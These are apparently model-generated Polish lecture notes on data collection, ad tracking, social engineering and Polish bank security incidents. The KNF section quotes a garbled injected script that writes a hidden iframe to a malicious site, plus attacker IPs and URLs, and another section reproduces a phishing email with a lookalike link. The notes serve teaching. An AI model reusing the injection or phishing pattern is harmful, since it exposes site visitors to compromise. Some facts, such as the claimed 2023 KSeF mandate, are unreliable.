# Qwen 3 Max Thinking - Run 2

Token count: 14820
Word count: 5510
Character count: 42833

---

# Notatki z Wykładu: Bezpieczeństwo Cyberprzestrzeni, Inżynieria Społeczna i Ecosystem Danych

## Wstęp do tematyki danych i ich wykorzystania

Dane stanowią kluczowy zasób w dzisiejszym świecie technologicznym. Systemy gromadzące, przetwarzające i analizujące informacje o użytkownikach stają się coraz bardziej zaawansowane, a ich wpływ na codzienne życie jest niezaprzeczalny. Warto zrozumieć, jak te dane są wykorzystywane, zarówno w celach optymalizacyjnych, jak i komercyjnych.

Jednym z podstawowych kierunków wykorzystania danych jest optymalizacja serwisów internetowych. Firmy gromadzą informacje o sposobie korzystania z ich platform w celu poprawy szybkości działania i responsywności interfejsów. Analiza zachowań użytkowników pozwala na dostosowanie zawartości oraz funkcjonalności w sposób maksymalnie odpowiadający ich oczekiwaniom. W rezultacie użytkownik uzyskuje informacje szybciej, a serwis staje się bardziej intuicyjny w obsłudze.

Innym istotnym zastosowaniem danych jest obserwacja i analiza sprzężenia zwrotnego z mediów społecznościowych, wyszukiwarek internetowych oraz innych platform, gdzie użytkownicy aktywnie generują treści. Dane te są wykorzystywane do optymalizacji oraz pozycjonowania produktów, nawet tych, które jeszcze nie zostały wprowadzone na rynek. Ten proces polega na publikowaniu atrakcyjnych materiałów reklamowych przedstawiających produkt, który formalnie jeszcze nie istnieje. Następnie, poprzez monitorowanie reakcji użytkowników w różnych źródłach (komentarze w mediach społecznościowych, liczba kliknięć, trendy wyszukiwania), przedsiębiorstwa mogą ocenić potencjalny popyt na produkt. Taka analiza pozwala nie tylko określić optymalną skalę produkcji, ale także dostosować cenę dla poszczególnych regionów geograficznych.

Po wprowadzeniu produktu na rynek, dane zebrane od użytkowników służą do monitorowania cyklu życia produktu, szczególnie w przypadku oprogramowania. Warto zauważyć, że testowanie oprogramowania nigdy nie jest w 100% wyczerpujące – gdyby tak było, żaden produkt nigdy nie opuściłby fazy testowej. Zamiast tego, oprogramowanie jest przekazywane klientom po przejściu określonych testów, a ewentualne błędy i podatności bezpieczeństwa są identyfikowane w trakcie rzeczywistego użytkowania. Feedback użytkowników jest kluczowy w szybkim wykrywaniu i naprawianiu problemów, szczególnie tych krytycznych, które mogą znacząco wpływać na doświadczenie użytkownika.

Błędy w oprogramowaniu mogą przybierać różne formy: od degradacji jakości podzespołów sprzętowych po całkowite zawieszanie się urządzenia. Współczesne mechanizmy zbierania i analizy danych pozwalają na szybką identyfikację takich problemów i ich rozwiązanie przed dotarciem do szerszej grupy użytkowników.

Rysunek 1: [Slajd przedstawiający sieć wsparcia (Support Network) na Twitterze]
W tym miejscu warto wstawić pierwszy slajd przedstawiający strukturę sieciową na platformie Twitter. Ilustracja pokazuje tzw. "Support Network" (Sieć Wsparcia), gdzie głównym elementem jest centralne konto (w tym przypadku DellCares), które pełni rolę "hubu" (centrum). Wokół niego skupiają się liczne konta użytkowników ("spoke" - szprychy), które komunikują się zarówno z centrum, jak i między sobą. W sieci tej można zaobserwować różne podgrupy użytkowników dyskutujących o konkretnych problemach (np. #dellcares, #dellnevahold, #whatawaste). Na rysunku widać także osoby niezainteresowane ("isolates"), które nie wchodzą w interakcję z żadnym z kont w sieci.

Tego typu analiza sieci społecznościowych pozwala przedsiębiorstwom na lepsze zrozumienie potrzeb klientów oraz identyfikację potencjalnych problemów z produktami lub usługami. Poprzez monitorowanie interakcji w sieciach społecznościowych, firmy mogą szybciej reagować na problemy i dostosowywać swoje strategie komunikacji oraz obsługi klienta.

Rysunek 2: [Slajd przedstawiający strukturę Broadcast Network na Twitterze]
Kolejny slajd ilustruje inną strukturę sieciową – "Broadcast Network" (Sieć Nadawcza). W tej konfiguracji mamy do czynienia z jednym dominującym kontem (hubem), które rozsyła informacje do dużej liczby odbiorców (spoke). W przeciwieństwie do sieci wsparcia, odbiorcy w sieci nadawczej rzadko komunikują się bezpośrednio między sobą. Taką strukturę często obserwujemy podczas kampanii społecznych lub promocji wydarzeń (np. hashtag #killthetrode). Na rysunku widoczne są gęsto połączone grupy (G1-G7), które reprezentują społeczności zainteresowane konkretnym tematem. Warto zauważyć, że nawet w sieciach nadawczych powstają podgrupy użytkowników, którzy aktywnie ze sobą współpracują.

Oba typy struktur sieciowych (wsparcia i nadawczej) mają swoje zastosowania w biznesie. Sieci wsparcia są szczególnie przydatne do budowania społeczności wokół marki i zapewniania wsparcia klientom, podczas gdy sieci nadawcze skutecznie służą do rozpowszechniania informacji i promowania produktów.

## Systemy podatkowe i ewolucja gromadzenia danych

W 2018-2019 roku nastąpiły istotne zmiany w polskim systemie podatkowym związane z ewolucją gromadzenia danych. Pierwotnie dane gromadzone z różnych obszarów działalności gospodarczej doprowadziły do konieczności reformy w ordynacji podatkowej. Jednym z kluczowych elementów tej reformy był Jednolity Plik Kontrolny (JPK), który miał na celu scentralizowane przekazywanie danych do urzędu skarbowego.

Rysunek 3: [Slajd przedstawiający Jednolity Plik Kontrolny (JPK)]
Należy tutaj wstawić slajd przedstawiający różne typy JPK (Jednolitego Pliku Kontrolnego), który jest elektronicznym dokumentem zawierającym dane podatkowe. W 2019 roku obowiązywały różne wersje tego pliku:
- JPK_KR – dane z ksiąg rachunkowych
- JPK_WB – dane z wyciągów bankowych
- JPK_MAG – dane z magazynów
- JPK_VAT – dane z ewidencji zakupu i sprzedaży VAT
- JPK_FA – dane o fakturach VAT
- JPK_PKPIR – dane z podatkowej księgi przychodów i rozchodów
- JPK_EWP – dane z ewidencji przychodów
- JPK_SFF – sprawozdania finansowe elektroniczne

Istotnym mankamentem pierwotnego systemu JPK było to, że pliki te były przesyłane raz na miesiąc, co uniemożliwiało weryfikację danych w czasie rzeczywistym. Ograniczenie to zmotywowało Ministerstwo Finansów do stworzenia bardziej zaawansowanego systemu – Krajowego Systemu e-Faktur (KSeF), który od 1 stycznia 2023 roku wprowadził obowiązek przekazywania faktur VAT do systemu w czasie rzeczywistym. W momencie wystawienia faktury, dane są automatycznie przesyłane do Ministerstwa Finansów, co pozwala na natychmiastową weryfikację i wykrywanie nieprawidłowości.

System KSeF nie tylko uszczelnia nadzór podatkowy, ale także umożliwia analizę powiązań między przepływem towarów na podstawie faktur. Dzięki temu urzędy mogą identyfikować potencjalne schematy unikania opodatkowania i nielegalne obroty towarowe.

Rysunek 4: [Slajd przedstawiający koncepcję dynamicznego cenotworzenia]
W tym miejscu wstawiamy slajd przedstawiający koncepcję dynamicznego cenotworzenia, która została omówiona na wykładzie. Ilustracja pokazuje dwa scenariusze transakcji: "TERAZ" (obecny system) i "JUTRO" (przewidywana ewolucja). W obecnym systemie, klienci A i B kupują ten sam produkt (czekoladę) po tej samej cenie (10 zł). W przewidywanym scenariuszu "jutro", cena tego samego produktu może się różnić w zależności od profilu klienta – klient A płaci 6 zł, a klient B 10 zł.

Ta koncepcja dynamicznego cenotworzenia oparta na profilowaniu klientów jest już stosowana w niektórych branżach, szczególnie w przemyśle lotniczym i hotelarskim, gdzie ceny biletów i pokoi zależą od wielu czynników, w tym historii zakupów klienta, pory dnia, czy nawet lokalizacji geograficznej. W przyszłości możemy się spodziewać, że takie rozwiązania będą coraz bardziej powszechne w handlu detalicznym.

Na slajdzie widoczna jest także innowacja, która pojawiła się po wygłoszeniu wykładu – e-paragon. System e-paragonów pozwala klientom na otrzymywanie paragonów w formie elektronicznej zamiast papierowej. Decyzja o formie paragonu należy do klienta, co daje mu większą kontrolę nad swoimi danymi. Ministerstwo Finansów podkreśla, że nie będzie monitorowało procesu przesyłania e-paragonów do klientów, co ma na celu ochronę prywatności użytkowników.

Warto zauważyć, że dane gromadzone poprzez e-paragony są niezwykle wartościowe dla różnych podmiotów: banków, sieci handlowych oraz dużych korporacji technologicznych (Big Tech). Dlatego decyzje dotyczące implementacji tego systemu są często przedmiotem intensywnych negocjacji i sporów o dostęp do danych i ich wykorzystanie.

Pani/Pan jako przyszły specjalista technologiczny powinien/i pamiętać, że technologia ewoluuje bardzo dynamicznie. To, co jest przewidywane jako "jutro", często szybko staje się "dziś". Dlatego ważne jest śledzenie trendów i rozwoju systemów gromadzenia i przetwarzania danych.

## Ewolucja technologii internetowej i model biznesowy reklamy programowej

Początki internetu były stosunkowo proste. Pierwsze systemy, takie jak Gopher (stworzony w 1991 roku na Uniwersytecie Minnesoty), umożliwiały podstawowe operacje jak przeglądanie menu i pobieranie plików tekstowych. Dopiero z pojawieniem się World Wide Web (WWW) w latach 90. nastąpiła prawdziwa rewolucja w sposobie korzystania z internetu. Strony WWW zaczęły dynamicznie rozwijać swoje funkcjonalności, a po kilku latach pojawiły się specjalistyczne platformy, które stały się niezależnymi przedsiębiorstwami.

Rysunek 5: [Slajd przedstawiający model RTB (Real-Time Bidding) w reklamie programowej]
W tym miejscu należy wstawić slajd przedstawiający model licytacji w czasie rzeczywistym (RTB - Real-Time Bidding) w ekosystemie reklamy programowej. Ilustracja pokazuje złożony proces, który odbywa się w ciągu zaledwie 200 milisekund, kiedy użytkownik odwiedza stronę internetową:

1. Użytkownik odwiedza stronę internetową (wydawcy)
2. Serwer reklamowy wydawcy wysyła zapytanie na giełdę reklamową (SSP - Supply-Side Platform)
3. Giełda reklamowa rozsyła informacje o możliwości wyświetlenia reklamy do platform popytu (DSP - Demand-Side Platform)
4. Platformy DSP, działając w imieniu reklamodawców, składają oferty za wyświetlenie reklamy
5. Giełda reklamowa wybiera zwycięzcę i informuje o tym serwer reklamowy wydawcy
6. Serwer reklamowy wysyła zwycięską reklamę do przeglądarki użytkownika

Warto zauważyć, że w tym procesie brokerzy danych (DMP - Data Management Platform) odgrywają kluczową rolę, dostarczając informacje o profilu użytkownika, które wpływają na wysokość ofert składanych przez DSP. To właśnie te dane pozwalają reklamodawcom na precyzyjne dotarcie do docelowej grupy odbiorców.

Kluczowym elementem umożliwiającym ten proces jest technologia ciasteczek (cookies). Ciasteczka to małe kawałki danych przechowywane przez przeglądarkę internetową na urządzeniu użytkownika. Służą one do identyfikacji użytkownika podczas kolejnych wizyt na stronie. W ekosystemie reklamowym, ciasteczka pozwalają na śledzenie zachowań użytkownika w Internecie i budowanie jego profilu.

W procesie RTB, zapytanie wysyłane na giełdę reklamową zawiera wiele informacji o użytkowniku:
- identyfikator użytkownika (zazwyczaj w postaci ciasteczka)
- płeć (jeżeli została podana przez użytkownika)
- rok urodzenia
- numer IP
- lokalizacja geograficzna
- zainteresowania (na podstawie historii przeglądania)
- adres URL strony, z której użytkownik przybył
- tresci wyszukiwania, które doprowadziły użytkownika do danej strony

Te informacje pozwalają platformom DSP na dokładne określenie wartości użytkownika dla konkretnych reklamodawców. Im dokładniejsze dopasowanie profilu użytkownika do oczekiwań reklamodawcy, tym wyższa cena oferty składanej w licytacji.

Po zakończeniu licytacji następuje proces synchronizacji ciasteczek (cookie syncing/matching), który ma na celu powiązanie identyfikatorów użytkownika między różnymi platformami. Dzięki temu DSP (działające w imieniu reklamodawcy) może rozpoznać tego samego użytkownika w kolejnych licytacjach, co pozwala na bardziej spersonalizowane oferty.

Rysunek 6: [Slajd przedstawiający specyfikację HTTP Cookie (RFC)]
W tym miejscu należy wstawić slajd przedstawiający specyfikację HTTP Cookie opisaną w dokumencie RFC (Request for Comments). Dokument ten definiuje nagłówki HTTP Cookie i Set-Cookie, które umożliwiają serwerom HTTP przechowywanie stanu (cookies) w agentach użytkownika HTTP, pozwalając serwerom na utrzymywanie sesji stanowej w ramach głównie bezstanowego protokołu HTTP.

Specyfikacja ta zastępuje starszy dokument RFC 2965 i opisuje szczegółowe mechanizmy działania ciasteczek, w tym:
- Składnię i semantykę nagłówków Set-Cookie i Cookie
- Algorytmy przechowywania i przesyłania ciasteczek
- Atrybuty ciasteczek (Expires, Max-Age, Domain, Path, Secure, HttpOnly)
- Zagadnienia bezpieczeństwa i prywatności związane z ciasteczkami
- Mechanizmy zgodności z starszymi implementacjami

Warto zauważyć, że ciasteczka nie są wykorzystywane wyłącznie w protokole HTTP. Istnieje również koncepcja DNS Cookies (opisana w dokumencie RFC 7873), która stanowi lekki mechanizm zabezpieczeń transakcji DNS. DNS Cookies chronią serwery i klientów DNS przed różnymi atakami, w tym atakami typu denial-of-service (odmowa usługi) oraz cache poisoning (zatrucie pamięci podręcznej).

Rysunek 7: [Slajd przedstawiający zrzut z Wiresharka pokazujący przesyłanie ciasteczka DNS]
Należy tutaj wstawić slajd przedstawiający zrzut z programu Wireshark (narzędzia do analizy ruchu sieciowego), który pokazuje fragment pakietu sieciowego zawierającego ciasteczko DNS. Na zrzucie widoczny jest długi ciąg alfanumeryczny/binarny, który reprezentuje to ciasteczko. Ten fragment pakietu znajduje się w sekcji dodatkowej (additional section) odpowiedzi DNS.

Warto zauważyć, że ciasteczka DNS są tolerowane przez mechanizmy translacji adresów sieciowych (NAT, NAT-PT) i mogą być stopniowo wdrażane w istniejącej infrastrukturze. Ponieważ ciasteczka DNS są zwracane tylko do adresu IP, z którego zostały pierwotnie odebrane, nie mogą być ogólnie stosowane do śledzenia użytkowników Internetu.

## Tłemeryja stron internetowych i ukryte mechanizmy śledzenia

Firmy posiadają tak dużą chęć pozyskania danych o użytkownikach, że wykorzystują nawet najmniejsze elementy stron internetowych do śledzenia zachowań. Jednym z najpopularniejszych, ale mało znanych mechanizmów jest tzw. "piksel śledzący" (tracking pixel) – mały obrazek 1x1 piksel umieszczany na stronie, który pozostaje niewidoczny dla użytkownika, ale pozwala na zbieranie danych o jego aktywności.

Rysunek 8: [Slajd przedstawiający piksel śledzący z Niebezpiecznika]
W tym miejscu należy wstawić slajd przedstawiający zrzut z analizy piksla śledzącego znalezionej na stronie Niebezpiecznik.pl. Piksel ten został umieszczony w treści strony i ma następujące parametry:
- Format: GIF 89a
- Rozmiar: 1x1 piksel
- Wielkość pliku: 44 bajty
- Ścieżka URL: https://www.facebook.com/tr/
- Parametry przekazywane w URL: id=172323760174485&ev=Microdata&dl=https%3A%2F%2Fniebezpiecznik.pl%2F&rl=&if=false&...

Ten pojedynczy piksel pozwala na zbieranie różnych informacji o użytkowniku, w tym:
- Bezpośredniego adresu IP użytkownika
- Adresu strony, z której użytkownik przybył
- Parametrów przekazanych w URL (identyfikator strony, typ zdarzenia, itp.)
- Czasu wizyty na stronie
- Rodzaju przeglądarki i systemu operacyjnego

Niestety, nawet serwisy, które ostrzegają użytkowników przed niebezpieczeństwami prywatności w Internecie (jak Niebezpiecznik.pl), mogą samodzielnie wykorzystywać tego typu mechanizmy śledzenia, bez odpowiedniego poinformowania o tym swoich użytkowników.

Warto zauważyć, że pojedynczy piksel może być wykorzystywany do podstawowego śledzenia odwiedzin strony, ale w bardziej zaawansowanych scenariuszach, wiele pikseli może być umieszczonych na różnych częściach strony, aby śledzić, które sekcje strony użytkownik ogląda i jak długo w nich przebywa. Te informacje mogą być następnie powiązane z zainteresowaniem konkretnymi produktami lub treściami.

## Monitorowanie serwisów publicznych i śledzenie użytkowników

Ciekawym zjawiskiem jest monitorowanie i śledzenie użytkowników przez serwisy publiczne, które są finansowane z budżetu państwowego. Badania przeprowadzone w 2019 roku (dokument prawdopodobnie dostępny pod adresem niebezpiecznik.pl) wykazały, że wiele instytucji publicznych w Europie umieszcza mechanizmy śledzenia na swoich stronach internetowych.

Rysunek 9: [Slajd przedstawiający mapę sieci serwisów śledzących]
W tym miejscu należy wstawić slajd przedstawiający mapę sieci serwisów śledzących, które współpracują z różnymi stronami internetowymi. Ilustracja pokazuje złożoną sieć połączeń między różnymi domenami, w tym:
- securityplatform.com
- stroeer-dsp.adclear.com
- addthis.com
- ipredictive.com
- adthekx.com
- adform.net
- adgear.com
- everesttech.net
- demdex.net
- orrt.com
- adotmob.com
- adelement.com
- adunity.com
- vhaac.com
- adx1.com
- iotanalytics.com
- dable.io
- dailyotion.com
- ignitionone.com
- scorecardresearch.com
- semasio.com
- de17a.com
- delta-projects.com
- infectiousmedia.com
- digitalaudience.io
- innovid.com
- sharethis.com
- dyntrk.com
- instagram.com
- adfonic.com
- eqads.com
- sumo.com
- ezmob.com
- smartadserver.com
- us.exelator.com
- blueka.com
- mathtag.com
- tapad.com
- fifty.io
- neustar.com
- tealium.com
- twiago.com
- google.com
- bing.com
- facebook.com
- linkedin.com
- twitter.com
- yahoo.com

Na mapie widoczne są trzy główne kategorie serwisów:
1. Tracing domains (domeny śledzące) – niebieskie pola
2. Tracking companies (firmy śledzące) – czerwone pola
3. Ad networks (sieci reklamowe) – zielone pola

Warto zauważyć, że nawet instytucje publiczne, które powinny działać w interesie obywateli, używają tych samych mechanizmów śledzenia co komercyjne strony internetowe. Francja, Włochy, Wielka Brytania i inne kraje europejskie miały w owym czasie wiele takich przypadków. W Polsce w badaniu uwzględniono tylko dwa serwisy, ale rzeczywista liczba jest prawdopodobnie znacznie wyższa.

Rysunek 10: [Slajd przedstawiający śledzenie treści wrażliwych]
W tym miejscu należy wstawić slajd prezentujący tematy stron publicznych, na których wykryto mechanizmy śledzenia. Wśród śledzonych treści znajdowały się bardzo wrażliwe tematy:
- HIV (w różnych językach: angielskim, hiszpańskim, francuskim, włoskim, niemieckim)
- Ciąża i prawa macierzyńskie
- Choroby psychiczne (depresja poporodowa, lęki)
- Alkoholizm i uzależnienia
- Choroby nowotworowe (rak) i ubezpieczenia zdrowotne
- Usługi dla rodzin z problemami społecznymi

Śledzenie użytkowników odwiedzających strony z takimi wrażliwymi treściami jest szczególnie niepokojące, ponieważ dane te mogą być wykorzystane do profilowania osób w bardzo osobistych i intymnych kategoriach. Użytkownicy odwiedzający serwisy publiczne poszukujący informacji o HIV czy ciężkich chorobach nie powinni być śledzeni i profilowani przez komercyjne podmioty.

To zjawisko podkreśla potrzebę wprowadzenia bardziej rygorystycznych regulacji dotyczących ochrony danych osobowych, zwłaszcza na stronach publicznych finansowanych z budżetu państwowego. Obywatele powinni mieć pewność, że korzystając z usług publicznych, ich prywatność jest chroniona.

## Inżynieria społeczna i socjotechnika

W dobie cyfrowej zmieniają się nie tylko technologie, ale także metody wykorzystywane do manipulacji ludźmi. Pojęcie "inżynieria społeczna" (social engineering) odnosi się do technik manipulacji ludźmi w celu uzyskania od nich poufnych informacji lub skłonienia ich do określonych działań. W przeszłości techniki te wykorzystywały głównie kanały fizyczne (listy, spotkania osobiste), dziś dominują kanały cyfrowe (e-maile, wiadomości SMS, połączenia telefoniczne).

Rysunek 11: [Slajd przedstawiający przykłady socjotechniki w formie listu]
W tym miejscu należy wstawić slajd przedstawiający przykład socjotechniki w formie oficjalnie wyglądającego listu z Kancelarii Prawa Własności Intelektualnej LEX SUPERIOR. List ten jest wzorem pisma wysyłanego do rzekomo winnych rozpowszechniania nielegalnej treści w sieci BitTorrent. Dokument zawiera:
- Oficjalne dane firmy (adres, KRS, NIP, REGON)
- Numer konta bankowego
- Kwotę odszkodowania (750 zł)
- Pseudoreferencje prawne
- Wzmiankę o przeprowadzonym dochodzeniu przez Policję
- Informację o wewnętrznym postępowaniu w sprawie

List ten jest starannie zaprojektowany, aby wyglądać jak oficjalny dokument prawny. Zawiera wiele elementów sprawiających wrażenie wiarygodności, takich jak numery rejestracyjne firmy, odniesienia do aktów prawnych oraz pseudonaukowe sformułowania. W rzeczywistości jest to próba zastraszenia użytkownika i skłonienia go do zapłacenia niewłaściwego odszkodowania.

Warto zauważyć, że firma LEX SUPERIOR rzeczywiście istnieje i była zaangażowana w tego typu działania. Komenda Miejska Policji w Olsztynie rzeczywiście prowadziła dochodzenie w sprawie nielegalnego rozpowszechniania treści w sieci BitTorrent (sygn. akt I Ds 1180/14). Jednak firma wykorzystywała te oficjalne dochodzenia do zbierania danych o użytkownikach, których adresy IP zostały wykryte w procesie śledztwa, a następnie wysyłania do nich żądań odszkodowań.

To podejście pokazuje, jak podatności mogą istnieć nie tylko w technologii, ale także w procedurach prawnych i ludzkich zachowaniach. Bezpieczeństwo musi być rozumiane szeroko – nie wystarczy zabezpieczyć technologiczną warstwę systemu, trzeba także zwrócić uwagę na procedury organizacyjne i edukację użytkowników.

## Zasady psychologiczne wykorzystywane w socjotechnice

W procesie wpływu na decyzje ludzi wykorzystuje się pewne uniwersalne zasady psychologiczne. Zrozumienie tych zasad pozwala zarówno na ochronę przed manipulacją, jak i na bardziej skuteczną komunikację. Następujące reguły są szczególnie często wykorzystywane w socjotechnice:

Rysunek 12: [Slajd przedstawiający 7 reguł socjotechniki]
W tym miejscu należy wstawić slajd prezentujący 7 podstawowych reguł socjotechniki:

1. Reguła wzajemności – mówi o tym, że w odpowiedzi na dobro (pomoc, wsparcie, podarunek) otrzymane od kogoś, czujemy natychmiastową i nieodpartą chęć odwzajemnienia. Dlatego w marketach często oferuje się degustacje produktów – po przyjęciu gratisu trudno odmówić zakupu.

2. Reguła konsekwencji – zgodnie z nią, angażując się w coś, będziemy dążyć do realizacji zamierzonego celu (impuls aktywujący). Gdy zaczniemy działać zgodnie z czyimiś oczekiwaniami, mamy tendencję do kontynuowania tej ścieżki.

3. Reguła dowodu społecznego – zgodnie z nią łatwiej jest nas przekonać do czegoś, jeśli zostanie udowodnione, że inni również tak myślą lub się zachowują. Jest to ewolucyjnie ugruntowana zasada – w czasach prehistorycznych osoby, które podążały za grupą, miały większe szanse na przetrwanie.

4. Reguła sympatii – jeśli kogoś lubimy, to dużo chętniej ulegamy jego prośbom niż osobom dla nas obojętnym. Dlatego w reklamach często występują uznani aktorzy lub osoby kojarzone z pozytywnymi cechami.

5. Reguła autorytetu – mówi, że trudno sprzeciwić się komuś, kto wydaje się lub jest "postawiony wyżej" niż my lub wydaje się mądrzejszy, bardziej doświadczony. Autorów książek, ekspertów medialnych czy oficerów policji traktujemy z naturalnym poszanowaniem.

6. Reguła niedostępności – zgodnie z nią, wzrasta nasze przekonanie o wartości czegoś, co jest czasowo lub długotrwale niedostępne. Ograniczona edycja produktu zyskuje na atrakcyjności właśnie ze względu na swoją rzadkość.

7. Reguła wartości (maksymalizacji własnego zysku) – rzeczy wartosciowe walczymy chętniej i częściej niż o te mniej wartościowe. Oceniamy wartość przedmiotu nie tylko przez pryzmat jego funkcjonalności, ale także przez potencjalny zysk z jego posiadania.

Zrozumienie tych zasad pozwala na lepsze rozpoznawanie prób manipulacji i krytyczną ocenę sytuacji, w których jesteśmy naciskani do podjęcia określonych decyzji.

## Komunikacja werbalna i niewerbalna

W procesie komunikacji kluczowe znaczenie ma nie tylko to, co mówimy (komunikacja werbalna), ale także to, jak mówimy i jak się zachowujemy (komunikacja niewerbalna). Komunikacja werbalna opiera się na słowie, natomiast komunikacja niewerbalna obejmuje ruchy ciała, mimikę twarzy, kontakt wzrokowy, gesty oraz wygląd fizyczny.

W dobie cyfrowej systemy informatyczne nauczyły się analizować i interpretować komunikację niewerbalną. Algorytmy wykorzystywane w mediach społecznościowych i innych platformach potrafią rozpoznawać emocje na podstawie wyrazu twarzy, analizować ton głosu oraz interpretować zachowania użytkowników. Te dane są następnie wykorzystywane do_personalizowania treści i reklam.

Rysunek 13: [Slajd przedstawiający model komunikacji interpersonalnej]
W tym miejscu należy wstawić slajd ilustrujący model komunikacji interpersonalnej. Na diagramie widoczne są dwa poziomy komunikacji:
1. Wskaźnik przekazu – prezentuje strukturę komunikacji (nadawca, komunikat, odbiorca)
2. Komunikacja werbalna i niewerbalna – prezentuje kanały komunikacji

Model ten podkreśla, że nawet kiedy świadomie kontrolujemy komunikację werbalną, komunikacja niewerbalna często ujawnia nasze prawdziwe emocje i intencje. Systemy informatyczne są coraz lepiej przystosowane do analizy tych subtelnych sygnałów, co pozwala na głębsze zrozumienie zachowań użytkowników.

Warto zauważyć, że wirtualne spotkania (np. przez Zoom czy Teams) dają systemom dodatkowe możliwości obserwacji komunikacji niewerbalnej. Kamerki internetowe skierowane na twarze użytkowników dostarczają danych o reakcjach emocjonalnych na prezentowane treści. Te informacje mogą być wykorzystywane do modyfikacji treści w czasie rzeczywistym, aby maksymalnie zaangażować użytkownika.

## Podatności w systemach informatycznych – przykłady z praktyki

Systemy informatyczne, mimo ciągłego rozwoju technologii bezpieczeństwa, wciąż zawierają liczne podatności. Poniżej przedstawiamy kilka realnych przypadków luk bezpieczeństwa wykrytych w różnych instytucjach.

### Przypadek banku BZ WBK (obecnie Santander)

W marcu 2016 roku klienci banku BZ WBK (obecnie Santander) zgłosili nietypowe zjawisko – ich ustawienia konta dotyczące płatności w systemie Przelew24 zostały zmienione bez ich wiedzy. Konkretnie, opcja wymagająca potwierdzania płatności internetowych poprzez SMS lub token została wyłączona, co pozwalało na dokonywanie transakcji bez dodatkowej weryfikacji.

Rysunek 14: [Slajd przedstawiający fałszywy e-mail od BZ WBK]
W tym miejscu należy wstawić slajd przedstawiający przykładowy fałszywy e-mail podszywający się pod bank BZ WBK, który był rozsyłany do klientów w maju 2016 roku. E-mail sugerował blokadę konta i zachęcał do kliknięcia w link prowadzący do fałszywej strony logowania. Treść e-maila była starannie przygotowana, aby wyglądać jak oficjalna komunikacja bankowa:
- Data: 06.05.2016
- Temat: Blokada dostępu do konta BZ WBK
- Treść informująca o zablokowaniu konta z powodu "nieautoryzowanego dostępu"
- Link do weryfikacji w postaci: http://centrum24.pw/?email=email@ofiary.pl (podszywający się pod oficjalną stronę banku)
- Podpis "Zespół Bank Zachodni WBK S.A."
- Numer infolinii: 1 9999 (nieprawidłowy – prawdziwy numer infolinii BZ WBK to 801 999 999)

Bank w odpowiedzi na zgłoszenia klientów wyjaśnił, że zmiana sposobu autoryzacji Przelewu24 została wprowadzona we wrześniu 2015 roku. Od tej pory potwierdzanie płatności SMS-em lub tokenem nie było wymagane dla transakcji nieprzekraczających dziennego limitu 10 000 zł. Co ciekawe, bank przyznał, że każdy klient mógł zmienić te ustawienia według własnych preferencji, ale podstawowa konfiguracja została ustawiona na "nie".

Analiza przypadku wykazała prawdopodobną przyczynę problemu: informatyk odpowiedzialny za aktualizację systemu prawdopodobnie nieprawidłowo zaimplementował obsługę ustawień dla nowej funkcji. Zamiast zachować domyślną konfigurację "tak" (wymagaj potwierdzenia), ustawił ją na "nie" dla wszystkich klientów. Takie działanie jest sprzeczne z zasadami bezpieczeństwa, zgodnie z którymi domyślne ustawienia powinny maksymalizować bezpieczeństwo (zasada "default deny").

### Przypadek mBanku

Podobny problem wystąpił w mBanku, gdzie w czerwcu 2020 roku wykryto, że w części zalogowanej serwisu internetowego banku znajduje się zewnętrzny element śledzący (tracker) od firmy Gemius (adres: ghmpl.hit.gemius.pl). Wykorzystanie zewnętrznych trackerów w części zabezpieczonej banku jest niedopuszczalne, gdyż może prowadzić do wycieku poufnych informacji o klientach.

Rysunek 15: [Slajd przedstawiający zewnętrzny tracker w mBanku]
W tym miejscu należy wstawić slajd prezentujący fragment kodu źródłowego strony mBanku, w którym znajduje się zewnętrzny tracker. Widoczne są parametry przekazywane do serwera Gemius:
- GET/Xxxxxx/redot.gif?1=1&id=XXXXXXXs7&arg=0&sarg=btn-gray-dient%20navigationButton%20Historia%20operacji%20eKonto%20XX%20XXX%2CXX%20PLN
- Parametry odnoszące się do historii operacji i stanu konta

W odpowiedzi na sytuację mBank wyjaśnił, że:
1. Informacje przekazywane były w formie anonimowej, co nie pozwalało na powiązanie z rzeczywistym klientem
2. Dane te służyły wyłącznie do pomiaru ruchu na stronie banku
3. Skrypty zostały osadzone statycznie w domenie mBanku, ale przed uruchomieniem produkcyjnym nie zostały wystarczająco przetestowane
4. Dane gromadzone przez Gemius pozostawały własnością mBanku i nie były przekazywane innym podmiotom

Mimo tych wyjaśnień, sytuacja była niepokojąca, gdyż teoretycznie złośliwy podmiot mogłby skorelować dane z innych źródeł (np. z innych stron wykorzystujących tę samą platformę analityczną) i powiązać je z konkretnymi klientami banku.

### Przypadek Komisji Nadzoru Finansowego (KNF)

W kolejnym przypadku, serwis Komisji Nadzoru Finansowego (wówczas jeszcze bez litery "S" w nazwie) miał podatność bezpieczeństwa, która pozwalała na przekierowywanie ruchu przez serwery w Chinach. Użytkownicy ściągający pliki z serwera KNF mogli nieświadomie pobierać zainfekowane wersje dokumentów, które przeszły przez złośliwe serwery.

Rysunek 16: [Slajd przedstawiający podatność KNF]
W tym miejscu należy wstawić slajd prezentujący szczegóły ataku na serwisy KNF. Na slajdzie widoczne są:
- Zainfekowany fragment kodu: id=efHpTk src='https://sap.misapo document write("<div width='0px' height='0px'><iframe name=formaa°ch/vishop/viewjsp?pagenum=1'width='145px''height='146px style='left-2144px，position absolute；topOpx'></iframe></div>")'
- Hashe plików użytych w procesie infekcji (MD5, SHA1, SHA256)
- Potencjalnie złośliwe adresy IP serwerów:
  * 125.214.195.17
  * 196.29.166.218
- Potencjalnie złośliwe adresy URL:
  * http://sap.misapor.ch/vishop/view.jsp?pagenum=1
  * https://www.eye-watch.in/design/fancybox/Pnf.action

Atak ten był szczególnie niebezpieczny, ponieważ ofiarami byli pracownicy banków i instytucji finansowych, którzy pobierali ważne dokumenty regulacyjne. Zainfekowane pliki mogły zawierać złośliwe oprogramowanie umożliwiające zdalny dostęp do systemów bankowych.

## Bezpieczeństwo w kontekście czynnika ludzkiego

W wielu przypadkach największym punktem awaryjnym w systemach bezpieczeństwa jest nie technologia, ale czynnik ludzki. Błędy popełniane przez pracowników, brak odpowiedniego szkolenia czy niewłaściwe procedury organizacyjne często stanowią główne wektory ataków.

### Przykład Idea Banku

W jednym z przypadków pracownik Idea Banku (obecnie nieistniejącego) wysłał wiadomość e-mailową do wszystkich klientów banku, ale popełnił błąd w konfiguracji wiadomości. Zamiast użyć pola "BCC" (ukryta kopia), użył pola "TO" (do), co spowodowało ujawnienie adresów e-mail wszystkich klientów. Sytuacja ta mogła mieć poważne konsekwencje dla prywatności klientów oraz dla reputacji banku.

Analiza przyczyn tego incydentu wskazuje na kilka możliwych scenariuszy:
1. Pracownik był nowo zatrudniony i nie został odpowiednio przeszkolony
